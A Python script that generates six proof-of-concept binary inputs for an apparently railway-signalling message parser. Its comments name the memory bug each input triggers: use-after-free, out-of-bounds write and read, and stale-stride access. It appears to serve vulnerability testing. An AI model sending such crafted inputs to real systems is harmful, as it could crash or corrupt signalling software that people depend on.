#!/usr/bin/env python3
"""Generate leverframe Deep-6 PoC binaries (author-local; do not commit)."""

from pathlib import Path
import struct

ROOT = Path(__file__).resolve().parents[2]  # SigVault
MAGIC = 0x5256464C  # LVFR LE
VER = 1


def u8(x):
    return bytes([x & 0xFF])


def u16(x):
    return struct.pack("<H", x & 0xFFFF)


def u32(x):
    return struct.pack("<I", x & 0xFFFFFFFF)


def msg(kind, seq, body: bytes) -> bytes:
    assert len(body) <= 255
    return u8(kind) + u16(seq) + u8(len(body)) + body


def frame(msgs: list[bytes]) -> bytes:
    out = u32(MAGIC) + u16(VER) + u16(len(msgs))
    for m in msgs:
        out += m
    return out


# MsgKind
Occupy, Clear, AspectBurst, PointCmd = 1, 2, 3, 4
RouteSet, RouteCancel, Emergency, LayoutRemap = 5, 6, 7, 8
TimerTick, DescriberBind = 9, 10


def poc_a():
    # Bind berth 1 with label "TRN1", then clear → UAF via berth_label_at
    bind = u32(1) + b"TRN1"
    clear = u8(0) + u32(1)
    return frame([msg(DescriberBind, 1, bind), msg(Clear, 2, clear)])


def poc_b():
    # signal_count=16, fanout=8 → need 128 bytes, slab only 16 → OOB write
    sc, fo = 16, 8
    aspects = bytes([(i * 17) & 0xFF for i in range(sc * fo)])
    body = u16(sc) + u16(fo) + aspects
    return frame([msg(AspectBurst, 1, body)])


def poc_c():
    # Arm approach lock, emergency cancel (leaves timer), then tick → UAF
    route = u8(0) + u32(42) + u16(1) + b"TAGX"
    return frame(
        [
            msg(RouteSet, 1, route),
            msg(Emergency, 2, b""),
            msg(TimerTick, 3, u16(5)),
        ]
    )


def poc_d():
    # outer_len=4, inner_claimed=64 → OOB read in decode_command_payload
    body = u32(7) + u16(4) + u16(64) + b"ABCD"
    return frame([msg(PointCmd, 1, body)])


def poc_e():
    # Two timetable windows, drop first slot, walk → UAF
    w1 = u8(1) + u32(10) + u32(0) + u32(100) + b"A"
    w2 = u8(1) + u32(20) + u32(0) + u32(100) + b"B"
    cancel = u8(0) + u32(10)
    return frame(
        [
            msg(RouteSet, 1, w1),
            msg(RouteSet, 2, w2),
            msg(RouteCancel, 3, cancel),
        ]
    )


def poc_f():
    # Occupy with stride=8 count=4, then remap to stride=1 count=4 → stale stride OOB
    cid = 99
    occ = u32(cid) + u16(8) + u16(4) + bytes(range(40))
    # remap: n=1, circuit_id, stride=1, count=4, name
    remap = u16(1) + u32(cid) + u16(1) + u16(4) + b"C1"
    return frame([msg(Occupy, 1, occ), msg(LayoutRemap, 2, remap)])


def main():
    mapping = {
        "poc_lf_a.bin": poc_a(),
        "poc_lf_b.bin": poc_b(),
        "poc_lf_c.bin": poc_c(),
        "poc_lf_d.bin": poc_d(),
        "poc_lf_e.bin": poc_e(),
        "poc_lf_f.bin": poc_f(),
    }
    for name, data in mapping.items():
        path = ROOT / name
        path.write_bytes(data)
        print(f"wrote {path} ({len(data)} bytes)")


if __name__ == "__main__":
    main()
